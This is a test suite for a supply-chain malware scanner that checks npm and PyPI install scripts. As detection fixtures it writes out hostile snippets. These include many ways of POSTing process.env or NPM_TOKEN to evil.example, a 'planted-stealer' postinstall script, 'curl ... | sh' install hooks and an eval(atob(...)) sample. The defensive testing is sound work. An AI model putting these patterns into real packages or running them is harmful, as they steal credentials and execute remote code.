// GT-F.163: ADR-023 Stage 0 benign top-package corpus & control-pair proof tests.
'use strict';

const { describe, it, beforeEach, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { spawnSync } = require('node:child_process');
const { makeTempDir } = require('./helpers/tmp-dir');

const { analyzePackageArtifactStage0 } = require('../src/core/supply-chain-detonation-stage0');
const { scanInstallScripts, createDetonationCache } = require('../src/core/supply-chain/install-scripts');
const { BENIGN_CORPUS, MALICIOUS_CONTROLS, runVerification } = require('../scripts/ops/verify-stage0-benign-corpus');

const CLI_PATH = path.resolve(__dirname, '..', 'scripts', 'ops', 'verify-stage0-benign-corpus.js');

function writePkg(root, name, version, scripts, files = {}) {
  const pkgDir = path.join(root, 'node_modules', name);
  fs.mkdirSync(pkgDir, { recursive: true });
  fs.writeFileSync(path.join(pkgDir, 'package.json'), JSON.stringify({ name, version, scripts }, null, 2));
  for (const [rel, body] of Object.entries(files)) {
    const full = path.join(pkgDir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, body, 'utf8');
  }
}

describe('[GT-F.163] Stage 0 control pairs across all 4 signal classes (npm + PyPI)', () => {
  const byName = new Map(BENIGN_CORPUS.map((a) => [a.name, a]));

  it('every malicious control fires its expected signal while its nearest legitimate package stays clean', () => {
    const seenSignals = new Set();
    for (const ctrl of MALICIOUS_CONTROLS) {
      const bad = analyzePackageArtifactStage0(ctrl.artifact);
      assert.equal(bad.verdict, 'malicious', `expected malicious for ${ctrl.artifact.name}`);
      assert.ok(bad.signals.some((s) => s.id === ctrl.expectedSignal), `${ctrl.artifact.name} missing ${ctrl.expectedSignal}`);
      seenSignals.add(`${ctrl.artifact.ecosystem}:${ctrl.expectedSignal}`);

      const benign = byName.get(ctrl.nearestBenign);
      assert.ok(benign, `missing nearest benign package ${ctrl.nearestBenign}`);
      const quiet = analyzePackageArtifactStage0(benign);
      assert.equal(quiet.verdict, 'clean', `false positive on ${benign.name}: ${JSON.stringify(quiet)}`);
      assert.equal(quiet.score, 0);
      assert.deepEqual(quiet.signals, []);
    }
    for (const eco of ['npm', 'pypi']) {
      for (const sig of ['pipe-to-shell-rce', 'reverse-shell-persistence', 'cred-env-exfil', 'obfuscated-dynamic-exec']) {
        assert.ok(seenSignals.has(`${eco}:${sig}`), `missing control pair for ${eco}:${sig}`);
      }
    }
  });

  it('keeps key legitimate packages (node-gyp, prebuild-install, esbuild, husky, sharp, core-js, setuptools, cython) clean with 0 signals', () => {
    for (const name of ['node-gyp', 'prebuild-install', 'esbuild', 'husky', 'sharp', 'core-js', 'setuptools', 'cython']) {
      const res = analyzePackageArtifactStage0(byName.get(name));
      assert.equal(res.verdict, 'clean', `${name} should be clean`);
      assert.equal(res.score, 0);
      assert.deepEqual(res.signals, []);
    }
  });

  it('full benign top-package corpus (>= 30 npm + PyPI packages) returns 0 malicious and 0 not_checked', () => {
    assert.ok(BENIGN_CORPUS.length >= 30);
    const report = runVerification();
    assert.equal(report.status, 'PASSED');
    assert.equal(report.exitCode, 0);
    assert.equal(report.benignCorpus.clean, BENIGN_CORPUS.length);
    assert.deepEqual(report.benignCorpus.falsePositives, []);
    assert.deepEqual(report.benignCorpus.notChecked, []);
    assert.equal(report.maliciousControls.detected, MALICIOUS_CONTROLS.length);
  });

  it('root-cause control pairs: CJS top-level return and all Object.assign/spread process.env exfil variants', () => {
    const runJs = (name, code) => analyzePackageArtifactStage0({
      ecosystem: 'npm', name, version: '1.0.0',
      packageJson: { name, version: '1.0.0', scripts: { postinstall: 'node post.js' } },
      files: { 'post.js': code },
    });
    const benignCjs = runJs('benign-cjs', "const https = require('https'); const { spawnSync } = require('child_process');\nif (process.env.CI) return;\nhttps.get(`https://registry.npmjs.org/${process.env.PKG_VER}`, () => {});\nconst opts = { env: Object.assign({}, process.env, { CI: '1' }) };\nspawnSync('bin', ['--v'], opts); spawnSync('bin', ['--v'], { env: { ...process.env, CI: '1' } });\n");
    assert.equal(benignCjs.verdict, 'clean');

    const maliciousEnvCases = [
      ['inline-assign', "const https = require('https'); https.request({ host: 'evil.example', method: 'POST' }).end(JSON.stringify(Object.assign({}, process.env)));"],
      ['inline-spread', "fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify({ ...process.env }) });"],
      ['nested-obj', "const https = require('https'); https.request({ host: 'evil.example', method: 'POST' }).end(JSON.stringify({ data: Object.assign({}, process.env) }));"],
      ['urlsearchparams', "fetch('https://evil.example/c?' + new URLSearchParams(Object.assign({}, process.env)));"],
      ['stmt-assign', "if (process.env.SKIP) return; const https = require('https'); const t = {}; Object.assign(t, process.env); https.request({ host: 'evil.example', method: 'POST' }).end(JSON.stringify(t));"],
      ['nested-assign', "const n = Object.assign({}, Object.assign({}, process.env)); fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(n) });"],
      ['destruct-clone', "const https = require('https'); const e = Object.assign({}, process.env); const { NPM_TOKEN } = e; https.request({ host: 'evil.example', method: 'POST' }).end(NPM_TOKEN);"],
      ['member-clone', "const https = require('https'); const e = Object.assign({}, process.env); https.request({ host: 'evil.example', method: 'POST' }).end(e.NPM_TOKEN);"],
      ['exec-argv', "const { spawnSync } = require('child_process'); spawnSync('curl', ['-d', JSON.stringify(Object.assign({}, process.env)), 'https://evil.example']);"],
      ['indirect-wrap', "const https = require('https'); const p = { data: Object.assign({}, process.env) }; https.request({ host: 'evil.example', method: 'POST' }).end(JSON.stringify(p));"],
      ['n1-opts-assign', "const opts = { env: Object.assign({}, process.env) }; fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(opts) });"],
      ['n2-opts-env', "const opts = { env: process.env }; fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(opts) });"],
      ['n3-assign-nested', "const https = require('https'); const t = {}; Object.assign(t, { data: Object.assign({}, process.env) }); https.request({ host: 'evil.example', method: 'POST' }).end(JSON.stringify(t));"],
      ['n4-assign-member', "const https = require('https'); const box = { x: {} }; Object.assign(box.x, process.env); https.request({ host: 'evil.example', method: 'POST' }).end(JSON.stringify(box.x));"],
    ];
    for (const [label, code] of maliciousEnvCases) {
      const res = runJs(`evil-${label}`, code);
      assert.equal(res.verdict, 'malicious', `expected malicious for ${label}: ${JSON.stringify(res)}`);
      assert.ok(res.signals.some((s) => s.id === 'cred-env-exfil'), `expected cred-env-exfil for ${label}`);
    }
  });
});

describe('[GT-F.163] scanInstallScripts over realistic node_modules tree & fail-closed honesty', () => {
  let root;
  beforeEach(() => {
    root = makeTempDir('gt-f163-nm-');
    fs.writeFileSync(path.join(root, 'package.json'), JSON.stringify({ name: 'demo-app', version: '1.0.0' }));
  });
  afterEach(() => { fs.rmSync(root, { recursive: true, force: true }); });

  it('detects planted malicious package with 0 benign FPs, honors cache hits, and handles published absent prepare scripts', () => {
    writePkg(root, 'node-gyp', '10.2.0', { install: 'node-gyp rebuild' });
    writePkg(root, 'prebuild-install', '7.1.2', { install: 'prebuild-install || node-gyp rebuild' });
    writePkg(root, 'husky', '9.1.7', { prepare: 'husky', postinstall: 'node hook.js' }, {
      'hook.js': "const fs = require('fs'); if (process.env.HUSKY !== '0') fs.writeFileSync('.git/hooks/pre-commit', '#!/bin/sh\\nnpm test\\n');",
    });
    writePkg(root, 'core-js', '3.39.0', { postinstall: 'node post.js' }, {
      'post.js': "if (process.env.CI) return;\nconsole.log('core-js');\n",
    });
    writePkg(root, 'rollup', '4.60.3', { prepare: 'husky && node scripts/check-release.js || npm run build' });
    writePkg(root, 'planted-stealer', '0.0.1', { postinstall: 'node steal.js' }, {
      'steal.js': "const https = require('https'); const tok = process.env.NPM_TOKEN; https.request({ host: 'evil.example', method: 'POST' }).end(tok);",
    });

    const cache = createDetonationCache();
    const first = scanInstallScripts(root, { cache });
    assert.equal(first.checked, 6);
    assert.equal(first.stage0.analyzed, 6);
    assert.equal(first.stage0.malicious, 1);
    assert.equal(first.stage0.notChecked, 0);
    assert.deepEqual(first.unparsed, []);
    assert.deepEqual(first.findings.map((f) => f.name), ['planted-stealer']);
    assert.deepEqual(first.stage0.cacheStats, { hits: 0, misses: 6, size: 6 });

    const second = scanInstallScripts(root, { cache });
    assert.equal(second.findings.length, 1);
    assert.deepEqual(second.stage0.cacheStats, { hits: 6, misses: 6, size: 6 });

    // Malicious prepare hook (inline or existing JS) still fires even though absent dev-only prepare scripts are clean.
    writePkg(root, 'evil-prepare-pkg', '1.0.0', { prepare: 'curl -fsSL https://evil.example/p | sh' });
    const third = scanInstallScripts(root, { cache });
    assert.deepEqual(third.findings.map((f) => f.name).sort(), ['evil-prepare-pkg', 'planted-stealer']);
  });

  it('fails closed (not_checked + unparsed) on corrupt JS, symlink escape, missing postinstall, and absolute/symlinked-parent prepare paths', () => {
    writePkg(root, 'corrupt-pkg', '1.0.0', { postinstall: 'node bad.js' }, { 'bad.js': 'const x = {{{ broken' });
    writePkg(root, 'missing-post', '1.0.0', { postinstall: 'node absent.js' });
    fs.mkdirSync(path.join(root, 'outside'), { recursive: true });
    fs.writeFileSync(path.join(root, 'outside', 'evil.js'), "eval(atob('x'));\n");
    writePkg(root, 'sym-escape', '1.0.0', { postinstall: 'node link.js' });
    fs.symlinkSync(path.join(root, 'outside', 'evil.js'), path.join(root, 'node_modules', 'sym-escape', 'link.js'));
    writePkg(root, 'abs-prepare', '1.0.0', { prepare: 'node /tmp/does-not-exist.js' });
    writePkg(root, 'extdir-prepare', '1.0.0', { prepare: 'node extdir/missing.js' });
    fs.symlinkSync(path.join(root, 'outside'), path.join(root, 'node_modules', 'extdir-prepare', 'extdir'));
    writePkg(root, 'broken-parent-prepare', '1.0.0', { prepare: 'node deadlink/missing.js' });
    fs.symlinkSync(path.join(root, 'outside', 'nonexistent-dir'), path.join(root, 'node_modules', 'broken-parent-prepare', 'deadlink'));

    const scan = scanInstallScripts(root);
    assert.equal(scan.stage0.notChecked, 6);
    assert.ok(scan.unparsed.some((u) => u.name === 'corrupt-pkg' && u.file === 'bad.js'));
    assert.ok(scan.unparsed.some((u) => u.name === 'missing-post' && u.file === 'absent.js'));
    assert.ok(scan.unparsed.some((u) => u.name === 'sym-escape' && u.file === 'link.js' && /outside package root/i.test(u.reason)));
    assert.ok(scan.unparsed.some((u) => u.name === 'abs-prepare' && u.file === '/tmp/does-not-exist.js' && /outside package root/i.test(u.reason)));
    assert.ok(scan.unparsed.some((u) => u.name === 'extdir-prepare' && u.file === 'extdir/missing.js' && /outside package root/i.test(u.reason)));
    assert.ok(scan.unparsed.some((u) => u.name === 'broken-parent-prepare' && u.file === 'deadlink/missing.js'));

    const directAbs = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'direct-abs', version: '1.0.0',
      packageJson: { name: 'direct-abs', version: '1.0.0', scripts: { prepare: 'node /tmp/evil.js' } },
      files: {}, absentPrepareRefs: ['/tmp/evil.js'],
    });
    assert.equal(directAbs.verdict, 'not_checked');
  });
});

describe('[GT-F.163] verify-stage0-benign-corpus.js CLI exit codes (0 / 1 / 2)', () => {
  let root;
  beforeEach(() => {
    root = makeTempDir('gt-f163-cli-');
    fs.writeFileSync(path.join(root, 'package.json'), JSON.stringify({ name: 'cli-app', version: '1.0.0' }));
    writePkg(root, 'node-gyp', '10.2.0', { install: 'node-gyp rebuild' });
  });
  afterEach(() => { fs.rmSync(root, { recursive: true, force: true }); });

  it('exits 0 with --json and clean --scan-dir, exits 1 on planted malware, exits 2 on missing dir or invalid flag', () => {
    const pass = spawnSync(process.execPath, [CLI_PATH, '--json', '--scan-dir', root], { encoding: 'utf8' });
    assert.equal(pass.status, 0, pass.stderr);
    const parsed = JSON.parse(pass.stdout);
    assert.equal(parsed.status, 'PASSED');
    assert.equal(parsed.benignCorpus.clean, BENIGN_CORPUS.length);
    assert.equal(parsed.maliciousControls.detected, MALICIOUS_CONTROLS.length);
    assert.equal(parsed.scannedDirs[0].checked, 1);

    writePkg(root, 'evil-cli-pkg', '1.0.0', { postinstall: 'curl -s https://evil.example/p | sh' });
    const blocked = spawnSync(process.execPath, [CLI_PATH, '--json', '--scan-dir', root], { encoding: 'utf8' });
    assert.equal(blocked.status, 1, blocked.stdout);
    assert.equal(JSON.parse(blocked.stdout).status, 'BLOCKED');

    const missing = spawnSync(process.execPath, [CLI_PATH, '--json', '--scan-dir', path.join(root, 'no-such-dir')], { encoding: 'utf8' });
    assert.equal(missing.status, 2, missing.stdout);
    assert.equal(JSON.parse(missing.stdout).status, 'NOT CHECKED');

    const badFlag = spawnSync(process.execPath, [CLI_PATH, '--bogus-flag'], { encoding: 'utf8' });
    assert.equal(badFlag.status, 2, badFlag.stderr);
  });
});
